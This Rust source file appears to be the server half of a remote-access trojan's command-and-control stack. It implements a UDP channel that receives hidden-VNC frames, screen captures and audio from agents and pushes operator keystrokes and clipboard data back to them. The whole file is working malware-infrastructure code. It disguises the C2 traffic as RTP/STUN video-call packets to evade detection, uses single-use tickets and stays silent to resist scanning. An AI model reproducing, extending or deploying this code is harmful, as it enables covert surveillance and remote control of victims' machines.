//! Server-side fast channel: UDP dataplane for HVNC/screen/A-V traffic.
//!
//! A single UDP socket serves every agent. Access is gated by single-use
//! tickets issued over the authenticated TLS channel (`fastchan:setup`),
//! so the UDP port carries no long-term identity material. Packets are
//! shaped as a video call (RTP data, STUN handshake/keepalives) and
//! ChaCha20-Poly1305 sealed. Frame fragments are reassembled with no
//! retransmission (stale/lossy frames are dropped, like real video);
//! server->agent input and clipboard records are acked and retransmitted.

use std::collections::HashMap;
use std::net::SocketAddr;
use std::sync::{Arc, OnceLock};
use std::time::Instant;

use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
use dashmap::DashMap;
use rand::RngCore;
use tokio::net::UdpSocket;
use tokio::sync::mpsc;
use tracing::{info, warn};

use crate::agent::handlers::hvnc::{FrameMeta, ViewRect};
use crate::fastchan as fc;
use crate::server::media;
use crate::server::session::hvnc;

/// A live agent flow keyed by its UDP peer address.
struct Flow {
    session_id: u32,
    key: fc::FastKey,
    ssrc: u32,
    /// Last downlink keepalive sent (liveness beacon for the agent).
    last_downkeepalive: Instant,
    /// RTP sequence + 90 kHz clock for our outbound packets.
    tx_seq: u16,
    tx_ts: u32,
    /// Frame reassembly buffers, keyed by frame id.
    frags: HashMap<u32, FragBuf>,
    last_frame_id: u32,
    /// Unacked server->agent records, keyed by ack id.
    pending: HashMap<u32, PendingItem>,
    next_ack_id: u32,
    last_seen: Instant,
    /// Downlink deemed dead: a reliable record (Input/ClipDown) exhausted
    /// its ack retry budget, so the agent is not receiving our UDP. The
    /// flow stays for UPLINK (frames), but operator input/clipboard fall
    /// back to the TLS command path until the next Hello re-key.
    downlink_dead: bool,
}

struct FragBuf {
    count: u16,
    got: u16,
    bytes: Vec<Option<Vec<u8>>>,
    started: Instant,
    rect: [i32; 4],
    stream: u8,
}

struct PendingItem {
    pkt: Vec<u8>,
    last_sent: Instant,
    retries: u8,
}

struct Ticket {
    session_id: u32,
    expires: Instant,
}

/// Process-wide registry (single UDP socket).
struct FastState {
    out_tx: mpsc::UnboundedSender<(SocketAddr, Vec<u8>)>,
    socket: Arc<UdpSocket>,
    flows: DashMap<SocketAddr, Flow>,
    /// session_id -> peer address, for server->agent injection.
    by_session: DashMap<u32, SocketAddr>,
    /// SHA-256(ticket) -> issue record. Single use, short expiry.
    tickets: DashMap<[u8; 32], Ticket>,
}

static STATE: OnceLock<Arc<FastState>> = OnceLock::new();
static ADVERTISED_HOST: OnceLock<String> = OnceLock::new();

/// Start the UDP listener. Never fatal: a port conflict or sandboxed
/// environment just disables the fast channel (agents fall back to the
/// TLS path).
pub fn start() {
    let cfg = crate::config::config();
    let port = cfg.server.hvnc_udp_port;
    if port == 0 {
        info!("fast channel disabled (server.hvnc_udp_port = 0)");
        return;
    }
    let bind = format!("{}:{}", cfg.server.hvnc_udp_bind, port);
    tokio::spawn(async move {
        let socket = match UdpSocket::bind(&bind).await {
            Ok(s) => s,
            Err(e) => {
                warn!("fast channel UDP bind {} failed: {} (feature disabled)", bind, e);
                return;
            }
        };
        let socket = Arc::new(socket);
        let (out_tx, mut out_rx) = mpsc::unbounded_channel::<(SocketAddr, Vec<u8>)>();
        let state = Arc::new(FastState {
            out_tx,
            socket: socket.clone(),
            flows: DashMap::new(),
            by_session: DashMap::new(),
            tickets: DashMap::new(),
        });
        if STATE.set(state.clone()).is_err() {
            warn!("fast channel started twice; ignoring second listener");
            return;
        }

        // Advertise address used in fastchan:setup commands: the explicit
        // config override wins; otherwise fall back to $RCM_FASTCHAN_HOST,
        // then the machine hostname (agents already resolve the C2 host
        // and it is typically the same box).
        let configured = crate::config::config().server.hvnc_udp_host.trim().to_string();
        let _ = ADVERTISED_HOST.set(if configured.is_empty() {
            // Empty means "same host as the panels/C2" (the default per
            // the operator request). The agent substitutes its own C2
            // host, which it already resolves, so the UDP flow lands on
            // the same public IP as the TLS checkins.
            std::env::var("RCM_FASTCHAN_HOST").unwrap_or_default()
        } else {
            configured
        });

        info!(port, host = advertised_host(), "fast channel UDP listener up (video-call profile)");

        let mut buf = vec![0u8; 2048];
        let mut tick = tokio::time::interval(std::time::Duration::from_millis(150));
        loop {
            tokio::select! {
                recv = socket.recv_from(&mut buf) => {
                    match recv {
                        Ok((n, peer)) => handle_datagram(&state, peer, &buf[..n]).await,
                        Err(e) => {
                            warn!("fast channel recv error: {}", e);
                            tokio::time::sleep(std::time::Duration::from_millis(50)).await;
                        }
                    }
                }
                out = out_rx.recv() => {
                    if let Some((peer, pkt)) = out {
                        let _ = socket.send_to(&pkt, peer).await;
                    }
                }
                _ = tick.tick() => housekeeping(&state),
            }
        }
    });
}

/// Host agents should dial for the UDP channel (config override, else the
/// machine's hostname; typically the same address as the TLS C2).
pub fn advertised_host() -> &'static str {
    // May be empty: the agent then dials its own C2 host (same as the
    // panels by default).
    ADVERTISED_HOST.get().map(|s| s.as_str()).unwrap_or("")
}

/// Current UDP port from config.
pub fn port() -> u16 {
    crate::config::config().server.hvnc_udp_port
}

fn sha256(b: &[u8]) -> [u8; 32] {
    let d = ring::digest::digest(&ring::digest::SHA256, b);
    let mut out = [0u8; 32];
    out.copy_from_slice(d.as_ref());
    out
}

/// Issue a single-use fast-channel ticket for a session. Returns the
/// setup payload the agent needs (host/port/ticket), or None when the
/// fast channel is disabled or not up yet.
pub fn issue_ticket(session_id: u32) -> Option<serde_json::Value> {
    let state = STATE.get()?;
    if port() == 0 {
        return None;
    }
    let mut ticket = [0u8; 32];
    rand::thread_rng().fill_bytes(&mut ticket);
    state.tickets.insert(
        sha256(&ticket),
        Ticket {
            session_id,
            expires: Instant::now() + std::time::Duration::from_secs(120),
        },
    );
    Some(serde_json::json!({
        "host": advertised_host(),
        "port": port(),
        "ticket": BASE64.encode(ticket),
    }))
}

/// True when a session has an established fast flow (routes can then skip
/// the legacy TLS command path).
pub fn fast_path_available(session_id: u32) -> bool {
    let Some(state) = STATE.get() else { return false };
    let Some(peer) = state.by_session.get(&session_id).map(|p| *p) else {
        return false;
    };
    // A flow with a dead downlink still carries uplink frames, but routes
    // must not send operator input into it: fall back to the TLS queue.
    state.flows.get(&peer).map(|f| !f.downlink_dead).unwrap_or(false)
}

/// True when the session flow exists but its downlink is degraded: routes
/// must not reseed tickets for it (the agent box drops our inbound UDP;
/// retrying just loses input for seconds per attempt). Cleared by the
/// next Hello (re-key), e.g. after a genuine network fix or session
/// reconnect.
pub fn downlink_dead(session_id: u32) -> bool {
    let Some(state) = STATE.get() else { return false };
    let Some(peer) = state.by_session.get(&session_id).map(|p| *p) else {
        return false;
    };
    state.flows.get(&peer).map(|f| f.downlink_dead).unwrap_or(false)
}

/// Server -> agent input event. Returns false when no flow exists (caller
/// falls back to the legacy command queue). Reliable: retransmitted until
/// acked or retired.
pub fn send_input(session_id: u32, wire_json: &str) -> bool {
    send_reliable(session_id, fc::Record::Input {
        ack_id: 0, // filled from the flow below
        json: wire_json.to_string(),
    })
}

/// Server -> agent clipboard push. Same reliability as input.
pub fn send_clip(session_id: u32, text: &str) -> bool {
    send_reliable(session_id, fc::Record::ClipDown {
        ack_id: 0,
        text: text.to_string(),
    })
}

fn send_reliable(session_id: u32, mut rec: fc::Record) -> bool {
    let Some(state) = STATE.get() else { return false };
    let Some(peer) = state.by_session.get(&session_id).map(|p| *p) else {
        return false;
    };
    let pkt = {
        let mut guard = state.flows.get_mut(&peer);
        let Some(flow) = guard.as_mut() else { return false };
        if flow.downlink_dead {
            return false;
        }
        let ack_id = flow.next_ack_id;
        flow.next_ack_id = flow.next_ack_id.wrapping_add(1);
        match &mut rec {
            fc::Record::Input { ack_id: a, .. } => *a = ack_id,
            fc::Record::ClipDown { ack_id: a, .. } => *a = ack_id,
            _ => {}
        }
        let body = rec.serialize();
        let hdr = fc::rtp_header(flow.tx_seq, flow.tx_ts, flow.ssrc, fc::PT_DOWNLINK, false);
        flow.tx_seq = flow.tx_seq.wrapping_add(1);
        flow.tx_ts = flow.tx_ts.wrapping_add(160); // ~1.8 ms of 90 kHz audio
        flow.pending.insert(ack_id, PendingItem {
            pkt: Vec::new(), // filled after sealing
            last_sent: Instant::now(),
            retries: 0,
        });
        let sealed = flow.key.seal(&hdr, &body);
        let mut pkt = hdr.to_vec();
        pkt.extend_from_slice(&sealed);
        pkt
    };
    // Record the wire packet for retransmission (single lock at a time).
    if let Some(mut flow) = state.flows.get_mut(&peer) {
        if let Some(item) = flow.pending.values_mut().find(|i| i.pkt.is_empty()) {
            item.pkt = pkt.clone();
        }
    }
    let _ = state.out_tx.send((peer, pkt));
    true
}

async fn handle_datagram(state: &Arc<FastState>, peer: SocketAddr, pkt: &[u8]) {
    // STUN-shaped: handshake only (keepalives also arrive STUN-shaped but
    // carry a sealed record and are handled after the flow exists - see
    // below; a bare binding request without a flow is ignored like NAT).
    if let Some((ty, body)) = fc::stun_unwrap(pkt) {
        if ty == 0x0001 {
            if let Some(fc::Record::Hello { ticket, nonce }) = fc::Record::parse(body) {
                hello(state, peer, ticket, nonce).await;
            }
        }
        return;
    }
    if !fc::looks_like_rtp(pkt) || pkt.len() < 12 + 28 {
        return;
    }
    let hdr = &pkt[..12];
    let sealed = &pkt[12..];

    // All flow mutation happens under ONE guard; outbound packets are
    // queued and sent after the guard drops (DashMap re-entrancy).
    let mut outbound: Vec<Vec<u8>> = Vec::new();
    let mut session_id = 0u32;
    let mut complete_frame: Option<fc::FrameHead> = None;
    let mut wire_lines: Vec<String> = Vec::new();
    let mut ack_up: Option<u32> = None;
    {
        let mut guard = state.flows.get_mut(&peer);
        let Some(flow) = guard.as_mut() else { return };
        flow.last_seen = Instant::now();
        session_id = flow.session_id;
        let Some(plain) = flow.key.open(hdr, sealed) else {
            warn!(%peer, session_id, "fast channel: auth failure, dropping flow");
            guard.take();
            drop(guard);
            state.flows.remove(&peer);
            state.by_session.remove(&session_id);
            return;
        };
        let Some(rec) = fc::Record::parse(&plain) else { return };
        match rec {
            fc::Record::Keepalive => {}
            fc::Record::Ack(id) => {
                flow.pending.remove(&id);
            }
            fc::Record::Frame(head) => {
                complete_frame = ingest_frame(flow, head);
            }
            fc::Record::Event { stream, seq, line } => {
                if stream == fc::STREAM_HVNC {
                    wire_lines.push(line);
                    ack_up = Some(seq);
                }
            }
            fc::Record::ClipUp { stream, seq, line } => {
                if stream == fc::STREAM_HVNC {
                    wire_lines.push(line);
                    ack_up = Some(seq);
                }
            }
            fc::Record::Hello { .. }
            | fc::Record::HelloAck { .. }
            | fc::Record::Input { .. }
            | fc::Record::ClipDown { .. }
            | fc::Record::Unknown(_) => {}
        }
        if let Some(id) = ack_up {
            let body = fc::Record::Ack(id).serialize();
            let h = fc::rtp_header(flow.tx_seq, flow.tx_ts, flow.ssrc, fc::PT_DOWNLINK, false);
            flow.tx_seq = flow.tx_seq.wrapping_add(1);
            let sealed = flow.key.seal(&h, &body);
            let mut out = h.to_vec();
            out.extend_from_slice(&sealed);
            outbound.push(out);
        }
    }

    for line in wire_lines {
        hvnc::handle_wire_line(session_id, &line);
    }
    if let Some(f) = complete_frame {
        dispatch_frame(session_id, f);
    }
    for out in outbound {
        let _ = state.out_tx.send((peer, out));
    }
}

async fn hello(state: &Arc<FastState>, peer: SocketAddr, ticket: [u8; 32], a_nonce: [u8; 16]) {
    let th = sha256(&ticket);
    let session_id = {
        let Some(t) = state.tickets.get(&th) else {
            return; // unknown/expired ticket: stay silent (scan resistance)
        };
        if t.expires < Instant::now() {
            state.tickets.remove(&th);
            return;
        }
        let id = t.session_id;
        drop(t);
        state.tickets.remove(&th); // single use
        id
    };

    let mut b_nonce = [0u8; 16];
    rand::thread_rng().fill_bytes(&mut b_nonce);
    let key = fc::FastKey::derive(&ticket, &a_nonce, &b_nonce);
    let mut rnd = [0u8; 10];
    rand::thread_rng().fill_bytes(&mut rnd);
    let ssrc = u32::from_be_bytes([rnd[0], rnd[1], rnd[2], rnd[3]]);
    let tx_seq = u16::from_be_bytes([rnd[4], rnd[5]]);
    let tx_ts = u32::from_be_bytes([rnd[6], rnd[7], rnd[8], rnd[9]]);

    let ack = fc::Record::HelloAck { nonce: b_nonce, ssrc, mtu: fc::MTU as u16 }.serialize();
    // Sealed with the ack key (derivable from the ticket + agent nonce
    // alone) so the client can open it before deriving the session key.
    let sealed = fc::FastKey::derive_ack(&ticket, &a_nonce).seal(b"rcm-fastchan-ack-v1", &ack);
    let pkt = fc::stun_wrap(0x0101, &sealed);
    let _ = state.out_tx.send((peer, pkt));

    // Evict any previous flow for this session (reconnect / re-key).
    if let Some((_, old_peer)) = state.by_session.remove(&session_id) {
        state.flows.remove(&old_peer);
    }
    state.flows.insert(peer, Flow {
        session_id,
        key,
        ssrc,
        last_downkeepalive: Instant::now(),
        tx_seq,
        tx_ts,
        frags: HashMap::new(),
        last_frame_id: 0,
        pending: HashMap::new(),
        next_ack_id: 1,
        last_seen: Instant::now(),
        downlink_dead: false,
    });
    state.by_session.insert(session_id, peer);
    info!(session_id, %peer, "fast channel flow established");
}

fn ingest_frame(flow: &mut Flow, head: fc::FrameHead) -> Option<fc::FrameHead> {
    if head.count == 0 || head.frag >= head.count {
        return None;
    }
    if head.frame_id <= flow.last_frame_id && flow.last_frame_id != 0 {
        return None; // stale frame: drop, like a video receiver would
    }
    // Bound reassembly memory: at most 4 pending frames per flow.
    if !flow.frags.contains_key(&head.frame_id) && flow.frags.len() >= 4 {
        let oldest = flow
            .frags
            .iter()
            .max_by_key(|(_, b)| b.started)
            .map(|(k, _)| *k);
        if let Some(k) = oldest {
            flow.frags.remove(&k);
        }
    }
    let buf = flow.frags.entry(head.frame_id).or_insert_with(|| FragBuf {
        count: head.count,
        got: 0,
        bytes: vec![None; head.count as usize],
        started: Instant::now(),
        rect: head.rect,
        stream: head.stream,
    });
    if buf.count != head.count || buf.bytes.len() != head.count as usize {
        flow.frags.remove(&head.frame_id);
        return None;
    }
    if buf.bytes[head.frag as usize].is_none() {
        buf.bytes[head.frag as usize] = Some(head.chunk);
        buf.got += 1;
    }
    if buf.got != buf.count {
        return None;
    }
    let buf = flow.frags.remove(&head.frame_id)?;
    flow.last_frame_id = head.frame_id;
    let mut data = Vec::new();
    for part in buf.bytes.into_iter().flatten() {
        data.extend_from_slice(&part);
    }
    Some(fc::FrameHead {
        stream: buf.stream,
        frame_id: head.frame_id,
        frag: 0,
        count: 1,
        rect: buf.rect,
        chunk: data,
    })
}

fn dispatch_frame(session_id: u32, f: fc::FrameHead) {
    match f.stream {
        fc::STREAM_HVNC => {
            let meta = FrameMeta {
                seq: f.frame_id as u64,
                ts_ms: chrono::Utc::now().timestamp_millis(),
                rect: ViewRect {
                    x: f.rect[0],
                    y: f.rect[1],
                    w: f.rect[2].max(0) as u32,
                    h: f.rect[3].max(0) as u32,
                },
            };
            hvnc::handle_frame_raw(session_id, meta, &f.chunk);
        }
        fc::STREAM_SCREEN => {
            let meta = FrameMeta {
                seq: f.frame_id as u64,
                ts_ms: chrono::Utc::now().timestamp_millis(),
                rect: ViewRect {
                    x: f.rect[0],
                    y: f.rect[1],
                    w: f.rect[2].max(0) as u32,
                    h: f.rect[3].max(0) as u32,
                },
            };
            media::handle_screen_raw(session_id, meta, &f.chunk);
        }
        fc::STREAM_AUDIO => {
            // rect = [channels, sample_rate, bits, 0]; chunk = PCM.
            media::handle_audio_chunk(session_id, f.frame_id as u64, f.rect, &f.chunk);
        }
        _ => {}
    }
}

fn housekeeping(state: &Arc<FastState>) {
    let now = Instant::now();
    let mut to_send: Vec<(SocketAddr, Vec<u8>)> = Vec::new();
    let mut dead: Vec<SocketAddr> = Vec::new();
    for mut entry in state.flows.iter_mut() {
        let peer = *entry.key();
        let flow = entry.value_mut();
        if now.duration_since(flow.last_seen) > std::time::Duration::from_secs(75) {
            dead.push(peer);
            continue;
        }
        flow.frags
            .retain(|_, b| now.duration_since(b.started) < std::time::Duration::from_secs(2));
        // Liveness beacon: a sealed RTP keepalive every ~15 s so the
        // agent can tell a dead flow (server restart / idle eviction /
        // re-key race) from a silent one and fall back to TLS.
        if !flow.downlink_dead && now.duration_since(flow.last_downkeepalive) >= std::time::Duration::from_secs(15) {
            flow.last_downkeepalive = now;
            let h = fc::rtp_header(flow.tx_seq, flow.tx_ts, flow.ssrc, fc::PT_DOWNLINK, false);
            flow.tx_seq = flow.tx_seq.wrapping_add(1);
            flow.tx_ts = flow.tx_ts.wrapping_add(160);
            let sealed = flow.key.seal(&h, &fc::Record::Keepalive.serialize());
            let mut pkt = h.to_vec();
            pkt.extend_from_slice(&sealed);
            to_send.push((peer, pkt));
        }
        let mut old: Vec<u32> = Vec::new();
        for (id, item) in flow.pending.iter_mut() {
            if now.duration_since(item.last_sent) <= std::time::Duration::from_millis(400) {
                continue;
            }
            if item.retries >= 10 || item.pkt.is_empty() {
                old.push(*id);
                continue;
            }
            item.retries += 1;
            item.last_sent = now;
            to_send.push((peer, item.pkt.clone()));
        }
        if !old.is_empty() && !flow.downlink_dead {
            // The agent never acked a reliable record within the retry
            // budget: its inbound UDP is gone (host/NAT/firewall drop).
            // Keep the flow for uplink frames but stop routing downlink
            // traffic to it; the API routes fall back to the TLS queue.
            flow.downlink_dead = true;
            warn!(%peer, session_id = flow.session_id, "fast channel: downlink dead (no acks), input falls back to TLS");
        }
        for id in old {
            flow.pending.remove(&id);
        }
    }
    for (peer, pkt) in to_send {
        let _ = state.out_tx.send((peer, pkt));
    }
    for peer in dead {
        if let Some((_, flow)) = state.flows.remove(&peer) {
            state.by_session.remove(&flow.session_id);
        }
    }
    // Expire unused tickets.
    state.tickets.retain(|_, t| t.expires > now);
}
